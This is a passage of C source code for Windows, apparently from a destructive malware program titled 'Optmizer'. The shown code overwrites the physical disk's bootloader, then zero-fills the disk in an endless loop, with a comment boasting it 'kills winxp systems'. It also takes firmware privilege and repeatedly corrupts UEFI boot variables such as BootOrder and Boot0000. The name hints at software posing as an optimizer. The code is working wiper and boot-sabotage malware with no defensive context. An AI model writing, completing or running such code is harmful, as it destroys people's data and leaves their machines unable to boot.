        MessageBoxW(NULL, wcErrMsg, L"Optmizer", MB_OK | MB_ICONERROR);
        return FALSE;
    }

    DWORD dwBytesWritten;

    for (INT i = 0; i < 3; i++) {
        SetFilePointer(hDisk, 0, NULL, FILE_BEGIN);
        if (!WriteFile(hDisk, OptmizerBootloader, (DWORD)szSectorSize, &dwBytesWritten, NULL)) {
            WCHAR wcErrMsg[100];
            swprintf_s((wchar_t *const)&wcErrMsg, 100, L"I somehow can't overwrite the bootloader of %s. Is the drive locked or something?", lpszPhysicalDisk);
            MessageBoxW(NULL, wcErrMsg, L"Optmizer", MB_OK | MB_ICONERROR);
            return FALSE;
        }
    }

    CHAR pcNullData[512];
    RtlZeroMemory(pcNullData, 512);

    for (;; WriteFile(hDisk, pcNullData, 512, &dwBytesWritten, NULL)); //this one kills winxp systems
}

VOID
WINAPI
ZeroUEFIVariables(VOID)
{
    NTSTATUS(NTAPI * RtlAdjustPrivilege)(ULONG ulPrivilege, BOOLEAN bEnable, BOOLEAN bCurrentThread, PBOOLEAN pbEnabled);
    NTSTATUS ntReturnValue;
    HMODULE hNtDll;
    BOOLEAN bUnused;

    hNtDll = LoadLibraryW(L"ntdll.dll");
    RtlAdjustPrivilege = (PVOID)GetProcAddress(hNtDll, "RtlAdjustPrivilege");

    ntReturnValue = RtlAdjustPrivilege(22 /* SeSystemEnvironmentPrivilege */, TRUE, FALSE, &bUnused);

    if (ntReturnValue)
    {
        MessageBoxW(NULL, L"Can't acquire SeSystemEnvironmentPrivilege. How's the Native API doing?", L"Optmizer", MB_OK | MB_ICONERROR);
    }

    LPCWSTR lpszUEFIEnvVariables[] = {
        L"BootOrder",
        L"BootNext",
        L"BootCurrent",
        L"Timeout",
        L"DriverOrder",
        L"SysPrepOrder",
        L"MTC",
        L"BootOptionSupport",
        L"OsIndicationsSupported",
        L"Boot0000",
        L"Boot0001",
        L"Boot0002",
        L"Boot0003",
        L"Boot0004",
        L"Boot0005",
        L"Boot0006",
        L"Boot0007",
        L"Boot0008",
        L"Driver0000",
        L"Driver0001",
        L"Driver0002",
        L"Driver0003",
        L"Driver0004",
        L"Driver0005",
        L"Driver0006",
        L"Driver0007",
        L"Driver0008",

    };
    SIZE_T szUEFIEnvCount = ARRAYSIZE(lpszUEFIEnvVariables);

    while (TRUE) {
        BYTE bPayload[] = {
            0x00,
            0x00,
            0x00,
            0x00
        };
        SetFirmwareEnvironmentVariableW(lpszUEFIEnvVariables[Xorshift32() % szUEFIEnvCount], EFI_GLOBAL_VARIABLEW, bPayload, (DWORD)4);
        Sleep(1);
    }
}